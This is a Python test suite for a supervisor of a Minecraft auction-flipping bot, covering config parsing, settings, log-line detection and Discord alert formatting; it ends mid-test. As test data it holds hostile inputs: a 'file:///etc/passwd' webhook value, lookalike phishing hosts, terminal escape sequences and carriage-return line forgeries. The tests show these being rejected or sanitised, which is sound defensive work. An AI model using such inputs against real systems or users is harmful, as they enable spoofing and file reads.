"""Pure logic: no processes, no network."""

import json
import math
import os
import subprocess
import sys
import time
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import support  # noqa: E402,F401  (sets up sys.path and test-mode variables)

from nijasc_tpm import (detectors, durations, fsutil, json5, messages, netstat, panel, selfupdate,  # noqa: E402
                        service, settings, stats, tpmconfig, tunnel, updater, webapp, webhook, worth)
from nijasc_tpm.notifier import Target, build_payload  # noqa: E402

# A config written the way TPM writes its own: comments, trailing commas, nested
# objects, URLs with // inside strings, backticks. (Not TPM's text; same shape.)
TPM_STYLE = r'''{

    //Put your minecraft IGN here. Several: ["a", "b"],
    "igns": ["Notch", "jeb_"],

    //Used in backend
    "discordID": "123456789012345678",

    /* block comment with "quotes" and // slashes */
    "webhook": "https://discord.com/api/webhooks/111111111111111111/abcdefghijklmnopqrstuvwx",
    "webhookFormat": "You bought [``{0}``](https://sky.coflnet.com/auction/{7}) for ``{2}``",
    "sendAllFlips": "",
    "useCookie": true,
    "autoCookie": "1h",
    "delay": 250,
    "percentOfTarget": ["0", "10b", 97],
    "skip": {
        "always": false,
        "minProfit": "25m",
    },
    "autoRotate": {
        "ign": "12r:12f"
    },
    "session": "11111111-2222-3333-4444-555555555555",

}'''


class DurationTests(unittest.TestCase):
    def test_parsing(self):
        cases = {"45s": 45, "5m": 300, "1h": 3600, "1h30m": 5400, "1.5h": 5400, "2d": 172800,
                 "1 h 30 m": 5400, "90": 90, 120: 120, "off": 0, "never": 0, "0": 0, "1w": 604800}
        for text, seconds in cases.items():
            self.assertEqual(durations.parse_duration(text), seconds, text)

    def test_rejects_nonsense(self):
        for bad in ["", "h", "5x", "1h30", "-5m", "5m5", "1e9d", None, True, [], "9999d", "m5"]:
            with self.assertRaises(durations.DurationError, msg=repr(bad)):
                durations.parse_duration(bad)
        with self.assertRaises(durations.DurationError):
            durations.parse_duration("off", allow_off=False)

    def test_formatting(self):
        self.assertEqual(durations.format_duration(5025), "1h 23m")
        self.assertEqual(durations.format_duration(59), "59s")
        self.assertEqual(durations.format_duration(90061), "1d 1h")
        self.assertEqual(durations.format_duration(0), "off")
        self.assertEqual(durations.format_duration(0.25), "250ms")
        self.assertEqual(durations.format_duration(None), "-")


class Json5Tests(unittest.TestCase):
    def test_tpm_style_document(self):
        data = json5.loads(TPM_STYLE)
        self.assertEqual(data["igns"], ["Notch", "jeb_"])
        self.assertEqual(data["webhook"], "https://discord.com/api/webhooks/111111111111111111/abcdefghijklmnopqrstuvwx")
        self.assertIn("https://sky.coflnet.com/auction/{7}", data["webhookFormat"])
        self.assertEqual(data["percentOfTarget"], ["0", "10b", 97])
        self.assertIs(data["skip"]["always"], False)
        self.assertEqual(data["delay"], 250)

    def test_json5_features(self):
        doc = """// c
        { unquoted: 'single', "hex": 0xFF, lead: .5, trail: 5., pos: +3, neg: -2.5e3,
          inf: Infinity, ninf: -Infinity, nan: NaN, nul: null, t: true,
          esc: 'a\\'b\\n\\x41\\u0042\\
c', $dollar_1: [1, 2, 3,], nested: {a: {b: [{}]}}, /* x */ }"""
        data = json5.loads(doc)
        self.assertEqual(data["unquoted"], "single")
        self.assertEqual(data["hex"], 255)
        self.assertEqual(data["lead"], 0.5)
        self.assertEqual(data["trail"], 5.0)
        self.assertEqual(data["pos"], 3)
        self.assertEqual(data["neg"], -2500.0)
        self.assertEqual(data["inf"], math.inf)
        self.assertEqual(data["ninf"], -math.inf)
        self.assertTrue(math.isnan(data["nan"]))
        self.assertIsNone(data["nul"])
        self.assertEqual(data["esc"], "a'b\nABc")
        self.assertEqual(data["$dollar_1"], [1, 2, 3])
        self.assertEqual(data["nested"], {"a": {"b": [{}]}})

    def test_agrees_with_json(self):
        samples = [{"a": [1, 2.5, -3, 1e3, "x\"y\\z\u00e9\n", None, True, {"b": []}]}, [], {}, "s", 0, -0.0, 12345678901234567890]
        for sample in samples:
            self.assertEqual(json5.loads(json.dumps(sample)), sample)
            self.assertEqual(json5.loads(json.dumps(sample, indent=4)), sample)
        self.assertEqual(json5.loads('"\\ud83d\\ude00"'), "\U0001F600")
        # what an error quotes of the file is its beginning only: in a file broken by hand, what
        # stands where a name belongs may be a secret that slipped a line
        for broken in ('{ igns: ["Notch"], sess1234567890abcdefSECRETsecretSECRET }', '{ webhook: sess1234567890abcdefSECRETsecretSECRET }'):
            with self.assertRaises(json5.JSON5Error) as caught:
                json5.loads(broken)
            self.assertIn("sess12345678\u2026", str(caught.exception))
            self.assertNotIn("SECRET", str(caught.exception))
        with self.assertRaises(json5.JSON5Error) as caught:
            json5.loads("{ delay 5 }")
        self.assertIn("'delay'", str(caught.exception))

    def test_errors_are_reported_not_crashes(self):
        bad = ["", "{", "[1,", '{"a" 1}', "{a:}", '"unterminated', "{a:1,,}", "01", "1.2.3", "tru", "{'a':1} x",
               "/* open", "{\"a\": 'line\nbreak'}", "0x", "+-1", "\"\\x4\"", "\"\\u12\"", "{1:2}", "[1 2]"]
        for text in bad:
            with self.assertRaises(json5.JSON5Error, msg=repr(text)):
                json5.loads(text)
        with self.assertRaises(json5.JSON5Error):
            json5.loads("[" * 5000)
        error = None
        try:
            json5.loads('{\n  "a": 1,\n  "b" 2\n}')
        except json5.JSON5Error as exc:
            error = exc
        self.assertEqual(error.line, 3)


class OtherPeoplesFilesTests(unittest.TestCase):
    """Files TPM writes are read like something a stranger sent: TPM is somebody else's program."""

    def setUp(self):
        self.home = support.make_home("units")
        self.paths = support.configure(self.home)
        self.paths.saved_data.mkdir(parents=True, exist_ok=True)

    def tearDown(self):
        support.cleanup(self.home)

    def test_only_an_ordinary_file_of_a_sensible_size_is_read(self):
        folder = self.home
        (folder / "plain").write_bytes(b"x" * 100)
        self.assertEqual(fsutil.read_regular(folder / "plain", 100), b"x" * 100)
        self.assertEqual(fsutil.read_regular(str(folder / "plain"), 100), b"x" * 100)
        self.assertIsNone(fsutil.read_regular(folder / "plain", 99))                     # too large
        self.assertIsNone(fsutil.read_regular(folder / "missing", 100))
        self.assertIsNone(fsutil.read_regular(folder, 100))                              # a folder
        os.symlink(str(folder / "plain"), str(folder / "link"))
        self.assertIsNone(fsutil.read_regular(folder / "link", 100))                     # a link is not followed
        os.symlink("/dev/zero", str(folder / "endless"))
        self.assertIsNone(fsutil.read_regular(folder / "endless", 100))
        os.mkfifo(str(folder / "pipe"))
        started = time.monotonic()
        self.assertIsNone(fsutil.read_regular(folder / "pipe", 100))                     # a pipe nobody writes to is not waited for
        self.assertLess(time.monotonic() - started, 1.0)

    def test_what_stands_in_the_place_of_tpms_files_stops_nothing(self):
        from nijasc_tpm import screens

        data = self.paths.saved_data
        for name, reader in (("panel-Notch.json", panel.read), ("screen-Notch.json", screens.read)):
            path = data / name
            os.mkfifo(str(path))
            started = time.monotonic()
            self.assertIsNone(reader(data, "Notch"), name)
            self.assertLess(time.monotonic() - started, 1.0)
            path.unlink()
            os.symlink("/dev/zero", str(path))
            self.assertIsNone(reader(data, "Notch"), name)
            path.unlink()
            path.write_text("[" * 100000)                                                # nested deeper than anything can be read
            self.assertIsNone(reader(data, "Notch"), name)
            path.write_text('{"v": 1, "at": 1e999}')
            self.assertIsNone(reader(data, "Notch"), name)
            path.unlink()
        self.assertEqual(panel.overview(data, ["Notch"])["accounts"], [])
        # a picture in the library that is no file
        library = screens.Library(self.home / "screens")
        (self.home / "screens").mkdir()
        os.mkfifo(str(self.home / "screens" / "1800000000a.json"))
        self.assertIsNone(library.get("1800000000a"))

    def test_a_number_of_thousands_of_digits_is_a_mistake_in_the_config_and_no_more(self):
        for text in ('{"delay": %s}' % ("9" * 5000), '{"delay": 0x%s}' % ("f" * 6000), '{"delay": -%s.5}' % ("1" * 5000), '{"delay": 1e%s}' % ("9" * 500)):
            with self.assertRaises(json5.JSON5Error, msg=text[:30]):
                json5.loads(text)
        self.assertEqual(json5.loads('{"delay": %s}' % ("9" * 300))["delay"], int("9" * 300))
        self.paths.tpm_config.write_text('{"igns": ["Notch"], "delay": %s}' % ("9" * 5000))
        with self.assertRaises(tpmconfig.TPMConfigError) as raised:
            tpmconfig.read(self.paths.tpm_config)
        self.assertIn("syntax error", str(raised.exception))


class SettingsTests(unittest.TestCase):
    def setUp(self):
        self.home = support.make_home("units")
        self.path = self.home / "nijasc-tpm.json"

    def tearDown(self):
        support.cleanup(self.home)

    def test_defaults_when_missing(self):
        loaded, problems = settings.load(self.path)
        self.assertEqual(problems, [])
        self.assertEqual(loaded.restart_every, 6 * 3600)
        self.assertTrue(loaded["auto_update"])
        self.assertFalse(loaded["web_enabled"])

    def test_bad_values_fall_back_and_are_reported(self):
        self.path.write_text(json.dumps({"restart_every": "soon", "auto_update": "maybe",
                                         "typo_key": 1, "max_backoff": "off", "web_port": 80,
                                         "webhook_url": "http://evil.example/api/webhooks/1/x"}))
        loaded, problems = settings.load(self.path)
        self.assertEqual(loaded.restart_every, 6 * 3600)
        self.assertEqual(loaded["web_port"], 8717)
        self.assertEqual(loaded["webhook_url"], "")
        self.assertEqual(len(problems), 6)
        self.assertTrue(any("typo_key" in p for p in problems))

    def test_broken_file_does_not_raise(self):
        self.path.write_text("{ not json")
        loaded, problems = settings.load(self.path)
        self.assertEqual(loaded.restart_every, 6 * 3600)
        self.assertEqual(len(problems), 1)
        self.path.write_text("[1,2]")
        self.assertEqual(len(settings.load(self.path)[1]), 1)

    def test_save_is_private_and_roundtrips(self):
        settings.update(self.path, {"restart_every": "6h", "ping_on_alert": "no", "tunnel": "quick"})
        self.assertEqual(os.stat(self.path).st_mode & 0o777, 0o600)
        loaded, problems = settings.load(self.path)
        self.assertEqual(problems, [])
        self.assertEqual(loaded.restart_every, 21600)
        self.assertFalse(loaded["ping_on_alert"])
        self.assertEqual(loaded["tunnel"], "quick")

    def test_an_installation_on_the_old_default_takes_the_new_one_once(self):
        # Every setting is written into the file, chosen or not: a file of an earlier version
        # says "1h" for the planned restart whether anybody wanted that or not.
        old = {"//": "a note", "restart_every": "1h", "stall_timeout": "30m", "typo_key": 1, "auto_update": "maybe"}
        self.path.write_text(json.dumps(old))
        os.chmod(str(self.path), 0o644)
        changed = settings.adopt_new_defaults(self.path)
        self.assertEqual(len(changed), 1)
        self.assertIn("restart_every is 6h now (it was 1h", changed[0])
        self.assertIn("nijasc-tpm config set restart_every 1h", changed[0])             # ... and how to have it back
        kept = json.loads(self.path.read_text())
        # nothing else in the file was touched, not even what is not understood
        self.assertEqual(kept, dict(old, restart_every="6h", _defaults=settings.DEFAULTS))
        self.assertEqual(os.stat(self.path).st_mode & 0o777, 0o600)
        loaded, problems = settings.load(self.path)
        self.assertEqual((loaded.restart_every, loaded.stall_timeout), (6 * 3600, 1800))
        self.assertEqual(len(problems), 2)                                              # the mark itself is no "unknown setting"
        # once: set back to an hour, it stays an hour
        settings.update(self.path, {"restart_every": "1h"})
        self.assertEqual(settings.adopt_new_defaults(self.path), [])
        self.assertEqual(settings.load(self.path)[0].restart_every, 3600)
        self.assertEqual(json.loads(self.path.read_text())["_defaults"], settings.DEFAULTS)

        # however the hour was written, and whatever else was chosen
        for value, expected in (("60m", "6h"), (3600, "6h"), ("1h0m", "6h"), ("2h", "2h"), ("off", "off"), ("30m", "30m"), ("soon", "soon"), (None, None)):
            self.path.write_text(json.dumps({"restart_every": value}))
            said = settings.adopt_new_defaults(self.path)
            self.assertEqual((json.loads(self.path.read_text())["restart_every"], len(said)), (expected, 1 if expected == "6h" and value != "6h" else 0), value)
            self.assertEqual(json.loads(self.path.read_text())["_defaults"], settings.DEFAULTS)
        # a file that never said it gets the new default anyway, and is marked
        self.path.write_text(json.dumps({"stall_timeout": "30m"}))
        self.assertEqual(settings.adopt_new_defaults(self.path), [])
        self.assertEqual(json.loads(self.path.read_text()), {"stall_timeout": "30m", "_defaults": settings.DEFAULTS})
        self.assertEqual(settings.load(self.path)[0].restart_every, 6 * 3600)
        # a change from the command line or the dashboard right after the update does not skip it
        self.path.write_text(json.dumps({"restart_every": "1h", "stall_timeout": "20m"}))
        settings.update(self.path, {"stall_timeout": "25m"})
        self.assertEqual((settings.load(self.path)[0].restart_every, settings.load(self.path)[0].stall_timeout), (6 * 3600, 1500))
        # ... unless the change is that very setting
        self.path.write_text(json.dumps({"restart_every": "1h"}))
        settings.update(self.path, {"restart_every": "1h"})
        self.assertEqual(settings.load(self.path)[0].restart_every, 3600)

    def test_a_settings_file_that_cannot_be_read_is_left_alone(self):
        self.assertEqual(settings.adopt_new_defaults(self.path), [])                    # none yet: nothing is made
        self.assertFalse(self.path.exists())
        for junk in ("{ not json", "[1, 2]", "", '"text"'):
            self.path.write_text(junk)
            self.assertEqual(settings.adopt_new_defaults(self.path), [])
            self.assertEqual(self.path.read_text(), junk)
        # a new installation is written with the mark, and is never looked at for this
        settings.save(self.path, {})
        before = self.path.read_text()
        self.assertEqual(json.loads(before)["_defaults"], settings.DEFAULTS)
        self.assertEqual(json.loads(before)["restart_every"], "6h")
        self.assertEqual(settings.adopt_new_defaults(self.path), [])
        self.assertEqual(self.path.read_text(), before)
        # a file nobody may write to: nothing is said to have changed
        self.path.write_text(json.dumps({"restart_every": "1h"}))
        from unittest import mock
        with mock.patch.object(settings, "atomic_write", side_effect=PermissionError("read-only")):
            self.assertEqual(settings.adopt_new_defaults(self.path), [])
        self.assertEqual(json.loads(self.path.read_text()), {"restart_every": "1h"})

    def test_the_readme_lists_every_setting_with_the_default_it_has(self):
        import re

        readme = (support.REPO / "README.md").read_text(encoding="utf-8")
        table = readme[readme.index("\n## Settings\n"):readme.index("\n## Updating nijasc-tpm\n")]
        rows = {}
        for line in table.splitlines():
            cells = [cell.strip() for cell in line.strip().strip("|").split("|")]
            if len(cells) >= 3 and cells[0].startswith("`"):
                keys = re.findall(r"`([a-z_]+)`", cells[0])
                defaults = [part.strip().strip("`") for part in cells[1].split(",")]
                self.assertEqual(len(keys), len(defaults), line)
                rows.update(zip(keys, defaults))
        self.assertEqual(sorted(rows), sorted(settings.SPECS))
        for key, spec in settings.SPECS.items():
            default = {True: "true", False: "false", "": "empty"}.get(spec.default, str(spec.default))
            self.assertEqual(rows[key], default, key)
        # and the dashboard's form has a name for each one it shows
        script = (support.REPO / "nijasc_tpm" / "web" / "app.js").read_text(encoding="utf-8")
        labels = script[script.index("const SETTING_LABELS = {"):script.index("// ------------------------------------------------------------------- tunnel")]
        for key, spec in settings.SPECS.items():
            if spec.web and key != "public_report":         # (the public report has a card of its own)
                self.assertRegex(labels, r"\b%s: '" % key, key)

    def test_the_limit_for_tpms_memory_is_a_number_of_megabytes(self):
        self.assertEqual(settings.Settings()["memory_limit"], 1500)
        for good, kept in ((0, 0), ("0", 0), (300, 300), ("2048", 2048), (1000000, 1000000)):
            self.assertEqual(settings.normalize("memory_limit", good), kept)
        for bad in (-1, "lots", 1.5, 1000001, None, True):
            with self.assertRaises(settings.SettingError, msg=repr(bad)):
                settings.normalize("memory_limit", bad)
        self.assertTrue(settings.SPECS["memory_limit"].web and settings.SPECS["idle_timeout"].web)       # both are in the dashboard's form
        self.assertEqual(settings.Settings().idle_timeout, 900)

    def test_minimums_apply_outside_test_mode(self):
        with support.env(NIJASC_TPM_TEST_MODE=None):
            with self.assertRaises(settings.SettingError):
                settings.normalize("restart_every", "5s")
            self.assertEqual(settings.normalize("restart_every", "off"), "off")
            with self.assertRaises(settings.SettingError):
                settings.normalize("max_backoff", "off")

    def test_webhook_validation(self):
        good = "https://discord.com/api/webhooks/123456789012345678/AbCdEf-_0123456789abcdef"
        self.assertEqual(settings.normalize("webhook_url", " <%s> " % good), good)
        self.assertEqual(settings.normalize("webhook_url", good + "?thread_id=42"), good + "?thread_id=42")
        self.assertEqual(settings.normalize("webhook_url", "https://canary.discordapp.com/api/v10/webhooks/123456789012345678/AbCdEf-_0123456789abcdef"),
                         "https://canary.discordapp.com/api/v10/webhooks/123456789012345678/AbCdEf-_0123456789abcdef")
        with support.env(NIJASC_TPM_ALLOW_LOCAL_WEBHOOK=None):
            for bad in ["file:///etc/passwd", "http://discord.com/api/webhooks/1/abc", "https://discord.com.evil.io/api/webhooks/123456789012345678/AbCdEf-_0123456789abcdef",
                        "https://evil.io/?x=https://discord.com/api/webhooks/123456789012345678/AbCdEf-_0123456789abcdef", "https://discord.com/api/webhooks/123456789012345678/AbCdEf-_0123456789abcdef\nX: y",
                        "http://127.0.0.1:8080/api/webhooks/1/abc"]:
                with self.assertRaises(settings.SettingError, msg=bad):
                    settings.normalize("webhook_url", bad)

    def test_legacy_translation(self):
        self.assertEqual(settings.from_legacy({"cycle_duration": "2h", "command": "./TPM-loader-linux", "screen_name": "TPM", "webhook_url": ""}),
                         {"restart_every": "2h"})
        self.assertEqual(settings.from_legacy({"command": "./custom.sh"})["command"], "./custom.sh")

    def test_dangerous_settings_are_not_web_editable(self):
        for key in ("command", "web_enabled", "web_port", "web_bind", "tunnel", "tunnel_hostname"):
            self.assertFalse(settings.SPECS[key].web, key)


class TpmConfigTests(unittest.TestCase):
    def setUp(self):
        self.home = support.make_home("units")
        self.path = self.home / "config.json5"

    def tearDown(self):
        support.cleanup(self.home)

    def test_names_from_the_file_carry_nothing_a_terminal_would_act_on(self):
        # "status", "doctor" and the setup print them, some as root, and TPM writes the file too
        self.assertEqual(tpmconfig.igns({"igns": ["\x1b]0;pwn\x07", " Notch ", "", 5, "a\u2028b", "\x00", "\x9bjeb_"]}), ["]0;pwn", "Notch", "ab", "jeb_"])
        self.assertEqual(tpmconfig.igns({"igns": "\x1b[2JNotch"}), ["[2JNotch"])
        self.assertEqual(tpmconfig.webhooks({"webhook": ["https://discord.com/api/webhooks/1/x\r\n", "\x00"]}), ["https://discord.com/api/webhooks/1/x"])

    def test_views(self):
        data = json5.loads(TPM_STYLE)
        self.assertEqual(tpmconfig.igns(data), ["Notch", "jeb_"])
        self.assertEqual(tpmconfig.discord_id(data), "123456789012345678")
        self.assertEqual(len(tpmconfig.webhooks(data)), 1)
        self.assertEqual(tpmconfig.auto_rotate_accounts(data), [])          # only TPM's placeholder
        data["autoRotate"]["Notch"] = "12f:12r"
        self.assertEqual(tpmconfig.auto_rotate_accounts(data), ["Notch"])
        self.assertEqual(tpmconfig.igns({"igns": [""]}), [])
        self.assertEqual(tpmconfig.igns({"igns": "Solo"}), ["Solo"])
        self.assertTrue(tpmconfig.problems({"igns": [""]}))
        self.assertEqual(tpmconfig.display_name("x" * 300), "(token login)")

    def test_update_keeps_other_values_and_is_private(self):
        self.path.write_text(TPM_STYLE)
        tpmconfig.update(self.path, {"igns": ["Steve"]})
        self.assertEqual(os.stat(self.path).st_mode & 0o777, 0o600)
        again = tpmconfig.read(self.path)
        self.assertEqual(again["igns"], ["Steve"])
        self.assertEqual(again["skip"], {"always": False, "minProfit": "25m"})
        self.assertEqual(again["session"], "11111111-2222-3333-4444-555555555555")

    def test_broken_file_gives_a_clear_error(self):
        self.path.write_text('{ "igns": ["a" }')
        with self.assertRaises(tpmconfig.TPMConfigError) as caught:
            tpmconfig.read(self.path)
        self.assertIn("line 1", str(caught.exception))
        self.assertEqual(tpmconfig.read_or_empty(self.path), {})

    def test_atomic_write_does_not_follow_planted_links(self):
        victim = self.home / "victim.txt"
        victim.write_text("precious")
        tmp_name = self.home / (".config.json5.%d.tmp" % os.getpid())
        os.symlink(str(victim), str(tmp_name))
        tpmconfig.write(self.path, {"igns": ["A"]})
        self.assertEqual(victim.read_text(), "precious")
        self.assertEqual(tpmconfig.read(self.path)["igns"], ["A"])


class DetectorTests(unittest.TestCase):
    MSA = ("To sign in, use a web browser to open the page https://www.microsoft.com/link "
           "and use the code ABCD1234 or visit http://microsoft.com/link?otc=ABCD1234")

    def test_real_lines(self):
        self.assertEqual(detectors.detect("Notch logged in!").ign, "Notch")
        self.assertEqual(detectors.detect("Trying to log into Notch").kind, detectors.LOGIN_ATTEMPT)
        kick = detectors.detect("[TPM] Notch kicked because You logged in from another location! :(")
        self.assertEqual((kick.ign, kick.kick, kick.text), ("Notch", detectors.KICK_OTHER_LOCATION, "You logged in from another location!"))
        ban = detectors.detect("[TPM] Notch kicked because You are temporarily banned for 29d from this server! :(")
        self.assertEqual(ban.kick, detectors.KICK_BANNED)
        self.assertEqual(detectors.detect("[TPM] Notch kicked because Server closed :(").kick, detectors.KICK_GENERIC)
        code = detectors.detect(self.MSA)
        self.assertEqual((code.kind, code.code, code.url), (detectors.MSA_CODE, "ABCD1234", "https://www.microsoft.com/link"))
        self.assertEqual(detectors.detect("There was an error: TypeError: x is undefined").text, "TypeError: x is undefined")
        self.assertEqual(detectors.detect("What's your minecraft name (caps matter): ").kind, detectors.IGN_PROMPT)

    def test_chat_cannot_fake_events(self):
        # Every chat line starts with its sender, so none of these may match.
        for prefix in ["Someone: ", "[MVP+] Someone: ", "[Chat] evil: ", "From Someone: ", "Party > Someone: ", "Guild > x: "]:
            for payload in ["Notch logged in!", "[TPM] Notch kicked because banned :(", self.MSA,
                            "There was an error: fake", "What's your minecraft name"]:
                self.assertIsNone(detectors.detect(prefix + payload), prefix + payload)
        # Coflnet's sentence about the free version is its own on a line of its own or after its
        # "[Coflnet]:", and nobody's when it is said in the chat
        free = "Until you do you are using the free version which will make less profit and your settings won't be saved"
        for line in [free, " " + free + " ", "[Coflnet]: Please log in. " + free]:
            self.assertEqual(detectors.detect(line).kind, detectors.COFL_NOT_LINKED, line)
        for prefix in ["Someone: ", "[312] [MVP+] Someone: ", "[Chat] evil: ", "From [VIP] Someone: "]:
            self.assertIsNone(detectors.detect(prefix + free), prefix)

    def test_a_carriage_return_cannot_make_one_line_look_like_two(self):
        # On a terminal, what follows a carriage return is written over what came before. A chat
        # message that carried one would have shown as "[Coflnet]: ..." and been read as that.
        link = "[Coflnet]: Please click %s to login" % self.COFL_LINK
        self.assertEqual(detectors.detect(link).kind, detectors.COFL_LOGIN_LINK)
        for forged in ["[Chat] evil: hi\r" + link, "From Someone: x\r\x1b[2K" + link, "[MVP+] a: b\rc\r" + link,
                       "Someone: x\rYou must be using Minecraft Version 99 or later to play SkyBlock!",
                       "Someone: x\r[TPM] Notch kicked because banned :(", "Someone: x\rNotch logged in!"]:
            cleaned = detectors.clean_line(forged)
            self.assertIsNone(detectors.detect(cleaned), cleaned)
            self.assertFalse(cleaned.startswith(("[Coflnet]", "[TPM]", "You must", "Notch")), cleaned)
            self.assertIn("\u23ce", cleaned)                        # one line, and it can be seen that it was made of two
        # the prompt in front of a line is how TPM itself prints: that still reads as the line
        for own in ["> \r" + link, "\r" + link, "> > \r\x1b[K" + link + "\r", "\x1b[90m> \x1b[0m\r" + link]:
            self.assertEqual(detectors.detect(detectors.clean_line(own)).kind, detectors.COFL_LOGIN_LINK, repr(own))

    TOO_OLD = "You must be using Minecraft Version 26.1 or later to play SkyBlock!"
    COFL_LINK = "https://sky.coflnet.com/authmod?mcid=Notch&conId=W25BxWMljQVrwAKc%2bEv0Zk8%3d"

    def test_hypixel_wanting_a_newer_minecraft(self):
        event = detectors.detect(self.TOO_OLD)
        self.assertEqual((event.kind, event.ign, event.text), (detectors.TOO_OLD, "", "26.1"))
        event = detectors.detect("Notch: " + self.TOO_OLD)                 # several accounts: TPM names the account
        self.assertEqual((event.kind, event.ign, event.text), (detectors.TOO_OLD, "Notch", "26.1"))
        self.assertEqual(detectors.detect("You must be using Minecraft Version 1.21.11 or later to play SkyBlock!").text, "1.21.11")
        kick = detectors.detect("[TPM] Notch kicked because You must be using ,Minecraft Version 26.1, or later to play SkyBlock! :(")
        self.assertEqual((kick.kind, kick.kick), (detectors.KICKED, detectors.KICK_TOO_OLD))
        self.assertEqual(detectors.required_version(kick.text), "26.1")
        self.assertEqual(detectors.required_version("You are banned"), "")
        for chat in ["[MVP+] Evil: ", "[Chat] evil: ", "From Evil: ", "Party > Evil: ", "Guild > x [G]: "]:
            self.assertIsNone(detectors.detect(chat + self.TOO_OLD), chat)
        for other in ["You must be using Minecraft", "You must be using Minecraft Version new or later",
                      " " + self.TOO_OLD.replace("You", "you")]:
            self.assertIsNone(detectors.detect(other), other)

    def test_coflnet_sign_in_lines(self):
        link = detectors.detect("[Coflnet]:  Please click %s to login" % self.COFL_LINK)
        self.assertEqual((link.kind, link.url, link.ign), (detectors.COFL_LOGIN_LINK, self.COFL_LINK, "Notch"))
        hello = detectors.detect("[Coflnet]: Hello Notch (jan*************@****l.com)")
        self.assertEqual((hello.kind, hello.ign), (detectors.COFL_SIGNED_IN, "Notch"))
        verify = detectors.detect("[Coflnet]: You connected from an unknown account. Please verify that you are "
                                  "indeed Notch by bidding 297 on a random auction. Alternative create one ending in 297")
        self.assertEqual((verify.kind, verify.ign, verify.code), (detectors.COFL_VERIFY, "Notch", "297"))
        # TPM saying that it placed that bid
        bid = detectors.detect("[TPM] Bid 297 coins for Coflnet's check. Coflnet needs up to a minute to notice.")
        self.assertEqual((bid.kind, bid.code), (detectors.COFL_BID, "297"))
        for other in ["[MVP+] Evil: [TPM] Bid 297 coins for Coflnet's check", "[TPM] Bidding 297 coins on an auction for Coflnet's check",
                      "[TPM] Sent the bid of 297 coins for Coflnet's check, but saw no confirmation."]:
            event = detectors.detect(other)
            self.assertFalse(event is not None and event.kind == detectors.COFL_BID, other)
        # Only Coflnet's own page is ever offered as a link, and only from Coflnet's own line.
        for bad in ["[Coflnet]:  Please click https://sky.coflnet.com.evil.io/authmod?mcid=Notch to login",
                    "[Coflnet]:  Please click https://evil.io/authmod?mcid=Notch&conId=1 to login",
                    "[Coflnet]:  Please click http://sky.coflnet.com/authmod?mcid=Notch to login",
                    "[Coflnet]:  Please click https://sky.coflnet.com/authmod?x=<script> to login",
                    "[Chat] evil: [Coflnet]:  Please click %s to login" % self.COFL_LINK,
                    "Evil: [Coflnet]:  Please click %s to login" % self.COFL_LINK,
                    "[MVP+] Evil: [Coflnet]: Hello Notch (x)"]:
            event = detectors.detect(bad)
            self.assertFalse(event is not None and event.kind in (detectors.COFL_LOGIN_LINK, detectors.COFL_SIGNED_IN), bad)

    def test_sign_in_link_never_comes_from_the_output(self):
        evil = self.MSA.replace("https://www.microsoft.com/link", "https://www.microsoft.com.evil.io/link")
        self.assertIsNone(detectors.detect(evil))
        self.assertEqual(detectors.detect(self.MSA).url, detectors.MSA_PAGE)

    def test_cleaning(self):
        raw = "\x1b[0m\x1b[1m\x1b[90m> \x1b[92mNotch logged in!\x1b[0m\r"
        self.assertEqual(detectors.clean_line(raw), "Notch logged in!")
        # words before a carriage return are kept: a line is never taken for only its last part
        self.assertEqual(detectors.clean_line("progress 10%\rprogress 100%"), "progress 10% \u23ce progress 100%")
        self.assertEqual(detectors.clean_line("> \rprogress 100%\r"), "progress 100%")
        hostile = "\x1b[31mred\x1b[0m\x1b[2J\x1b]0;title\x07\x1b]52;c;QUJD\x07\x1b[10;10Hok\x07\x00"
        safe = detectors.safe_for_terminal(hostile)
        self.assertEqual(safe, "\x1b[31mred\x1b[0mok")
        self.assertEqual(detectors.clean_line(hostile), "redok")


class MessageTests(unittest.TestCase):
    def _all(self):
        ctx = messages.Context("vps-1", ["Notch"], "0.9.0")
        huge = "x`y```z @everyone <@123> [click](https://evil.io) " * 400
        return [
            messages.online(ctx, startup=12, next_restart_at=1.8e9),
            messages.online(ctx, startup=12, next_restart_at=None, recovered_from="a crash", downtime=40),
            messages.restarting(ctx, uptime=3600), messages.restarted(ctx, downtime=20, next_restart_at=1.8e9),
            messages.crashed(ctx, how="exited with code 1", uptime=5, error=huge, tail=huge, retry_in=5, attempt=2),
            messages.crash_loop(ctx, failures=5, retry_every=300),
            messages.kicked(ctx, ign="Notch", reason=huge, retry_in=60),
            messages.other_location(ctx, ign="Notch", wait=600),
            messages.ban_suspected(ctx, ign="Notch", reason=huge, retry_in=60),
            messages.halted(ctx, why="Something", detail=huge),
            messages.outdated(ctx, needs="26.1", tpm_version="0.9.0", auto=True, check_every=1800),
            messages.outdated(ctx, needs=huge, tpm_version=huge, auto=False, check_every=1800),
            messages.login_required(ctx, code="ABCD1234", expires_at=1.8e9), messages.login_done(ctx),
            messages.startup_timeout(ctx, waited=300, retry_in=10, attempt=3, tail=huge, repeated=True),
            messages.stalled(ctx, silent_for=1200), messages.updated(ctx, old="0.9.0", new="0.9.1"),
            messages.download_failed(ctx, error=huge, retry_in=5), messages.paused(ctx, until=None),
            messages.paused(ctx, until=1.8e9), messages.stopped(ctx, ran_for=99, planned=1, crashes=2, kicks=3),
            messages.cofl_not_linked(ctx), messages.dashboard(ctx, url="https://a-b.trycloudflare.com", temporary=True),
            messages.test(ctx),
        ]

    def test_discord_limits(self):
        for message in self._all():
            embed = message.embed
            self.assertLessEqual(len(embed["title"]), 256)
            self.assertLessEqual(len(embed["description"]), 4096)
            total = len(embed["title"]) + len(embed["description"]) + len(embed["footer"]["text"])
            for field in embed.get("fields", []):
                self.assertTrue(field["name"] and field["value"])
                self.assertLessEqual(len(field["name"]), 256)
                self.assertLessEqual(len(field["value"]), 1024)
                total += len(field["name"]) + len(field["value"])
            self.assertLessEqual(total, 6000, embed["title"])
            json.dumps(embed)

    def test_untrusted_text_stays_inside_code_blocks(self):
        ctx = messages.Context("h", ["Notch"], "")
        nasty = "```\n[free coins](https://evil.io) @everyone ```"
        for message in (messages.kicked(ctx, ign="Notch", reason=nasty, retry_in=1),
                        messages.crashed(ctx, how="x", uptime=1, error=nasty, tail=nasty, retry_in=1, attempt=1)):
            for field in message.embed["fields"]:
                value = field["value"]
                self.assertTrue(value.startswith("```\n") and value.endswith("\n```"))
                self.assertNotIn("```", value[4:-4])
        self.assertEqual(messages.inline("a`b\nc"), "`a'b c`")

    def test_mentions_are_locked_down(self):
        target = Target("http://127.0.0.1:1/api/webhooks/1/a", "nijasc-tpm", "", "123456789012345678")
